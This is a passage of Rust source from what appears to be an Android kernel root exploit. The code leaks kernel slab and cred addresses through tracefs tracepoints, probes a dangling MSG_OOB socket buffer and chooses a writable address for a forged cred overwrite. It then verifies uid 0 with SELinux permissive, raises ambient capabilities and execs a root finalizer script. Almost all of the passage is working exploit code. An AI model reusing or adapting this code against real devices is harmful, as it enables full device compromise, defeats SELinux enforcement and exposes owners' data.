        parse(&buf, evid, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid) {
            println!(
                "[credleak] cand site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            if cred_site_match(x.site, slide) && x.req == cred_req() {
                found = Some((x.ptr, x.site));
                break;
            }
        }
        if found.is_some() {
            break;
        }
    }
    let _ = disable_kmalloc();
    found
}

/// An exec'd child inherits every uhid carrier and socket fd opened by the
/// exploit.  The credential child only needs stdio; dropping the rest keeps
/// the post-root shell and ksud from inheriting thousands of exploit fds.
fn close_inherited_fds() {
    let mut fds = Vec::new();
    if let Ok(dir) = std::fs::read_dir("/proc/self/fd") {
        for ent in dir.flatten() {
            if let Some(n) = ent.file_name().to_str().and_then(|s| s.parse::<i32>().ok()) {
                if n > 2 {
                    fds.push(n);
                }
            }
        }
    }
    for fd in fds {
        unsafe {
            let _ = close(fd);
        }
    }
}

/// Pick a 4G-aligned linear-map boundary that two live slab allocations
/// bracket.  The single-field cred write stores `T-8` at F, so F must be
/// mapped writable, while securebits=0 needs F's low 32 bits to be zero.
/// Deriving F from the cred alone is unsafe: the 4G window base can fall
/// below the RAM bank (or on the read-only kernel-image alias) and the
/// store faults.  Two real kmalloc pointers on both sides of a boundary
/// are evidence that boundary is present RAM in the same bank.
fn pick_faddr(cands: &[u64]) -> Option<u64> {
    let mut best: Option<(u64, u64)> = None; // (score bytes, boundary)
    let mut bounds: Vec<u64> = cands.iter().map(|&p| p & !0xFFFF_FFFFu64).collect();
    bounds.sort_unstable();
    bounds.dedup();
    for &b in &bounds {
        // 39-bit arm64 kernel direct map starts at 0xffffff8000000000.
        if b < 0xFFFF_FF80_0000_0000u64 {
            continue;
        }
        let below = cands.iter().copied().filter(|&p| p < b).max();
        let above = cands.iter().copied().filter(|&p| p >= b).min();
        if let (Some(lo), Some(hi)) = (below, above) {
            let dl = b - lo;
            let dh = hi - b;
            if dl <= 0x1_0000_0000 && dh <= 0x1_0000_0000 {
                let score = dl.max(dh);
                if best.map_or(true, |(s, _)| score < s) {
                    best = Some((score, b));
                }
            }
        }
    }
    best.map(|(_, b)| b)
}

#[cfg(test)]
mod faddr_tests {
    use super::pick_faddr;

    #[test]
    fn picks_proven_g142_boundary() {
        // The 2026-11-26 21:03 panic run's credleak candidates.  The cred's
        // own window (0xffffff8000000000) is the RO kernel-image alias; the
        // bracketed choice is the page the earlier g142 runs already used.
        let cands = [
            0xffffff8034e8c000,
            0xffffff892e3eb600,
            0xffffff8809d9c300,
            0xffffff8924a12820,
            0xffffff8b7f70c310,
            0xffffff8b572dd1f8,
            0xffffff80367a0630,
            0xffffff8a0a232b60,
            0xffffff8924a13ba0,
            0xffffff8b7f70db90,
            0xffffff8b572ddc18,
            0xffffff80367a0990,
            0xffffff8a0a232968,
            0xffffff8b7bb95a00,
            0xffffff8a4fb25e00,
            0xffffff8af6f30900,
            0xffffff88317a1500,
            0xffffff8950f18f80,
            0xffffff8033d399c0,
        ];
        assert_eq!(pick_faddr(&cands), Some(0xffffff8b00000000));
    }

    #[test]
    fn rejects_low_window_without_lower_neighbour() {
        let cands = [0xffffff8033d399c0, 0xffffff80367a0630];
        assert_eq!(pick_faddr(&cands), None);
    }

    #[test]
    fn picks_contiguous_ram_boundary() {
        let cands = [0xffffff80fff00000, 0xffffff8100001000];
        assert_eq!(pick_faddr(&cands), Some(0xffffff8100000000));
    }
}

/// Leak a child's post-exec cred: fork, have the child exec this same
/// binary with "credchild" (execve always allocates a fresh cred through
/// prepare_creds), and capture that kmem_cache_alloc record for the child's
/// pid.  The child polls /data/local/tmp/credchild_go, then reports its uid.
/// The optional post-chain path travels in argv because both execs use an
/// empty envp (the environment, including EK53361_POST, is not inherited).
pub fn leak_cred_exec(slide: u64) -> Option<(i32, u64)> {
    pin_cpu(0);
    let evid = match std::fs::read_to_string("/sys/kernel/tracing/events/kmem/kmem_cache_alloc/id")
    {
        Ok(t) => match t.trim().parse::<u32>() {
            Ok(v) => v,
            Err(_) => return None,
        },
        Err(_) => return None,
    };
    if !enable_event("kmem_cache_alloc") {
        println!("[credleak] trigger write failed");
        return None;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let token = format!("{}", std::process::id());
    let tok = format!("{token}\0");
    let post = std::env::var("EK53361_POST").unwrap_or_default();
    let pid = unsafe { fork() };
    if pid == 0 {
        let path = b"/proc/self/exe\0";
        let a0 = b"ek53361\0";
        let a1 = b"credchild\0";
        let post_c = std::ffi::CString::new(post.as_str()).unwrap();
        let mut argv: Vec<*const u8> = vec![a0.as_ptr(), a1.as_ptr(), tok.as_ptr()];
        if !post.is_empty() {
            argv.push(post_c.as_ptr() as *const u8);
        }
        argv.push(std::ptr::null());
        unsafe {
            syscall(
                221, /* execve */
                path.as_ptr() as c_long,
                argv.as_ptr() as c_long,
                0 as c_long,
            );
            _exit(1);
        }
    }
    if pid < 0 {
        println!("[credleak] fork failed");
        let _ = disable_event("kmem_cache_alloc");
        return None;
    }
    println!("[credleak] exec child pid={pid}");
    let mut found: Option<(i32, u64)> = None;
    // Keep every slab pointer this child allocated: they are live direct-map
    // addresses of this boot and bracket a safe 4G-aligned write target.
    let mut cands: Vec<u64> = Vec::new();
    let mut grace = 0u32;
    for _ in 0..600 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            if found.is_some() {
                grace += 1;
                if grace >= 12 {
                    break;
                }
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, evid, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid) {
            println!(
                "[credleak] cand site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            if !cands.contains(&x.ptr) {
                cands.push(x.ptr);
            }
            if found.is_none() && x.req == cred_req() && cred_site_match(x.site, slide) {
                found = Some((pid, x.ptr));
            }
        }
        if found.is_some() {
            // The cred usually appears early in the exec's allocation stream;
            // drain a short grace window so the candidate set covers the RAM
            // banks around it, not just the first few records.
            grace += 1;
            if grace >= 12 {
                break;
            }
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
    }
    if let Some((cpid, caddr)) = found {
        let faddr = pick_faddr(&cands).unwrap_or(0);
        if faddr != 0 {
            println!(
                "[credleak] bracketed F=0x{faddr:x} cands={}",
                cands.len()
            );
        } else {
            println!("[credleak] no bracketed F (cands={})", cands.len());
        }
        let _ = std::fs::write(
            "/data/local/tmp/credinfo",
            format!("{token} {cpid} {caddr:x} {faddr:x}\n"),
        );
    }
    let _ = disable_event("kmem_cache_alloc");
    found
}

/// Child side of the exec-based cred leak: wait for the parent's go marker,
/// then report uid/euid.
/// Zero-length iovec OOB recv.  iterate_and_advance2() clamps the copy
/// length to iter->count == 0 and returns before check_object_size, so the
/// kernel never dereferences skb->data, while trace_skb_copy_datagram_iovec
/// has already recorded the skb address at function entry.
/// Learn the MSG_OOB skb address while it is still a live queue entry.
/// The zero-length peek is trivially safe there (the skb has real fields),
/// so the dangling slot is never touched by a probe.
pub fn probe_live_oob(fd: c_int) -> u64 {
    ensure_tracing_on();
    let me = std::process::id() as i32;
    if !enable_sys("skb", "skb_copy_datagram_iovec") {
        println!("[oob] enable skb:skb_copy_datagram_iovec failed");
        return 0;
    }
    // Drain this CPU's backlog so only the fresh peek record can match.
    for _ in 0..64 {
        let b = read_cpu_raw(0, 1 << 20);
        if b.is_empty() {
            break;
        }
    }
    let _ = safe_oob_recv(fd, true);
    let mut s = 0u64;
    for _ in 0..8 {
        let b = read_cpu_raw(0, 1 << 20);
        if b.is_empty() {
            let ts = Timespec { sec: 0, nsec: 200_000 };
            unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
            continue;
        }
        let mut recs = Vec::new();
        parse_any(&b, 0, &mut recs);
        for r in &recs {
            // Shape match: the copy event carries our pid, the skb address
            // at p+8 and the OOB actor's chunk length (1) at p+16.  The
            // event id is kernel-specific, so do not require g142's 1059.
            if r.pid == me
                && r.req == 1
                && r.site != 0
                && (r.site >> 48) == 0xffff
            {
                s = r.site;
            }
        }
        if s != 0 {
            break;
        }
    }
    let _ = force_disable_sys("skb", "skb_copy_datagram_iovec");
    s
}

pub fn safe_oob_recv(fd: c_int, peek: bool) -> isize {
    let mut rb = [0u8; 1];
    let flags = MSG_OOB | MSG_DONTWAIT | if peek { MSG_PEEK } else { 0 };
    unsafe {
        recv(fd, rb.as_mut_ptr() as *mut c_void, 0, flags)
    }
}

/// Learn the dangling OOB skb address with the copy tracepoint; requires
/// skb:skb_copy_datagram_iovec to be enabled by the caller.
pub fn probe_oob_addr(fd: c_int) -> u64 {
    let me = std::process::id() as i32;
    let mut sink = Vec::new();
    read_all_cpus(&mut sink);
    let _ = safe_oob_recv(fd, true);
    let mut recs = Vec::new();
    read_all_cpus(&mut recs);
    let mut s = 0u64;
    for r in &recs {
        if r.pid == me && r.req == 1 && r.site != 0 && (r.site >> 48) == 0xffff {
            s = r.site;
        }
    }
    s
}

/// Validate the shell-only safe primitive on a live (non-UAF) socket:
/// the zero-length peek must not touch data, and the tracepoint must give
/// the skb address.
pub fn safetest() {
    ensure_tracing_on();
    let mut vp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) } != 0 {
        println!("[st] socketpair failed");
        return;
    }
    let me = std::process::id() as i32;
    let ob = b'X';
    let sr = unsafe { send(vp[1], &ob as *const u8 as *const c_void, 1, MSG_OOB) };
    println!("[st] send={sr} pid={me}");
    for it in 0..8 {
        let en = enable_sys("skb", "skb_copy_datagram_iovec");
        let mut sink = Vec::new();
        read_all_cpus(&mut sink);
        let pret = safe_oob_recv(vp[0], true);
        let mut raw_bytes = 0usize;
        let mut recs: Vec<RawRec> = Vec::new();
        let ncpu = std::thread::available_parallelism().map(|n| n.get()).unwrap_or(8);
        for cpu in 0..ncpu.min(16) {
            let buf = read_cpu_raw(cpu, 1 << 18);
            raw_bytes += buf.len();
            if !buf.is_empty() {
                parse_any(&buf, cpu, &mut recs);
            }
        }
        let n1059 = recs.iter().filter(|r| r.ev == EV_COPY_DGRAM).count();
        let nmine = recs.iter().filter(|r| r.ev == EV_COPY_DGRAM && r.pid == me).count();
        let _ = force_disable_sys("skb", "skb_copy_datagram_iovec");
        println!(
            "[st] it={it} en={en} peek={pret} raw={raw_bytes} ev1059={n1059} mine={nmine}"
        );
    }
    unsafe {
        let _ = close(vp[0]);
        let _ = close(vp[1]);
    }
}

/// Preserve the forged capability set across exec.  The real/effective uid is
/// already 0 and SELinux is permissive; raising inheritable+ambient lets the
/// selected loader and the manager's own ksud keep their effective
/// capabilities when the finalizer execs them.  The engine never loads a
/// module and never registers a manager itself.
fn retain_caps_for_finalizer() -> bool {
    #[repr(C)]
    struct CapHdr { version: u32, pid: i32 }
    #[repr(C)]
    #[derive(Clone, Copy, Default)]
    struct CapData { effective: u32, permitted: u32, inheritable: u32 }
    let mut hdr = CapHdr { version: 0x2008_0522, pid: 0 };
    let mut data = [CapData::default(); 2];
    if unsafe { syscall(90, &mut hdr as *mut CapHdr as u64, data.as_mut_ptr() as u64) } != 0 {
        return false;
    }
    for d in data.iter_mut() {
        d.effective = d.permitted;
        d.inheritable = d.permitted;
    }
    let mut hdr2 = CapHdr { version: 0x2008_0522, pid: 0 };
    if unsafe { syscall(91, &mut hdr2 as *mut CapHdr as u64, data.as_ptr() as u64) } != 0 {
        return false;
    }
    // PR_CAP_AMBIENT_RAISE only succeeds for a capability present in both
    // permitted and inheritable.  Loop the two 32-bit words (caps 0..63).
    for (word, d) in data.iter().enumerate() {
        for bit in 0..32u32 {
            if d.permitted & (1u32 << bit) != 0 {
                let cap = (word as u64) * 32 + bit as u64;
                if unsafe { syscall(167 /* prctl */, 47u64, 2u64, cap, 0u64, 0u64) } != 0 {
                    return false;
                }
            }
        }
    }
    true
}

/// Execute only the fixed, app-rendered post.sh boundary.  The finalizer is
/// the sole owner of module loading, registration, proof checks and SELinux
/// enforcement restoration.
fn exec_finalizer(post: &str) -> ! {
    let sh = std::ffi::CString::new("/system/bin/sh").unwrap();
    let a0 = std::ffi::CString::new("sh").unwrap();
    let a1 = std::ffi::CString::new(post).unwrap_or_default();
    let env_pairs = [
        "PATH=/system/bin:/vendor/bin:/product/bin:/system_ext/bin:/sbin:/data/local/tmp",
        "HOME=/data/local/tmp",
        "TMPDIR=/data/local/tmp",
        "ANDROID_DATA=/data",
        "ANDROID_ROOT=/system",
    ];
    let ev: Vec<std::ffi::CString> = env_pairs.iter().map(|v| std::ffi::CString::new(*v).unwrap()).collect();
    let mut argv: Vec<*const u8> = vec![a0.as_ptr() as *const u8, a1.as_ptr() as *const u8, std::ptr::null()];
    let mut envp: Vec<*const u8> = ev.iter().map(|v| v.as_ptr() as *const u8).collect();
    envp.push(std::ptr::null());
    unsafe {
        syscall(221 /* execve */, sh.as_ptr() as u64, argv.as_mut_ptr() as u64, envp.as_ptr() as u64);
    }
    let err = std::io::Error::last_os_error();
    let token = std::env::args().nth(2).unwrap_or_else(|| "0".to_string());
    let diag = format!("/data/local/tmp/postexec_{token}.txt");
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&diag) {
        use std::io::Write;
        let _ = writeln!(f, "execve /system/bin/sh {post} failed err={err}");
        let _ = f.sync_data();
    }
    println!("[credchild] finalizer exec failed: {err}");
    std::process::exit(1);
}

pub fn cred_child() {
    use std::io::Write;
    let token = std::env::args().nth(2).unwrap_or_else(|| "0".to_string());
    let post = std::env::args().nth(3)
        .filter(|p| !p.is_empty())
        .or_else(|| std::env::var("EK53361_POST").ok())
        .unwrap_or_default();
    close_inherited_fds();
    let go = format!("/data/local/tmp/credchild_go_{token}");
    let report = format!("/data/local/tmp/credchild_{token}.txt");
    let mut waited = 0u64;
    while waited < 3_600_000 && !std::path::Path::new(&go).exists() {
        let ts = Timespec { sec: 0, nsec: 100_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
        waited += 100;
    }
    if waited >= 3_600_000 {
        println!("[credchild] go marker timeout token={token}");
        std::process::exit(1);
    }
    let raise_rc = raise_effective();
    let setuid_rc = unsafe { syscall(146, 0u64) };
    let u = unsafe { getuid() };
    let e = unsafe { syscall(175 /* geteuid */) };
    let enforce = std::fs::read_to_string("/sys/fs/selinux/enforce")
        .map(|v| v.trim().to_string()).unwrap_or_else(|_| "unknown".into());
    let status = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
    let caps: Vec<&str> = status.lines().filter(|l| l.starts_with("CapEff:") || l.starts_with("CapPrm:") || l.starts_with("CapBnd:")).collect();
    let root_ok = u == 0 && e == 0 && enforce == "0";
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).write(true).truncate(true).open(&report) {
        let _ = writeln!(f, "uid={u} euid={e} enforce={enforce} capset_raise_rc={raise_rc} setuid_rc={setuid_rc}");
        for l in &caps { let _ = writeln!(f, "{l}"); }
        let _ = f.sync_data();
    }
    println!("[credchild-proof] uid={u} euid={e} enforce={enforce} setuid_rc={setuid_rc} capset_raise_rc={raise_rc}");
    if !root_ok {
        println!("[credchild-proof] gate failed: need uid=0 and SELinux permissive before handoff");
        std::process::exit(1);
    }
    if post.is_empty() {
        println!("[credchild-proof] no finalizer post supplied");
        std::process::exit(1);
    }
    let retained = retain_caps_for_finalizer();
    let diag = format!("/data/local/tmp/postexec_{token}.txt");
    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(&diag) {
        let _ = writeln!(f, "root uid={u} euid={e} enforce={enforce} caps_retained={retained} post={post}");
        let _ = f.sync_data();
    }
    println!("[credchild-proof] handoff post={post} caps_retained={retained}");
    if !retained {
        println!("[credchild-proof] ambient capabilities unavailable; refusing handoff");
        std::process::exit(1);
    }
    exec_finalizer(&post);
}
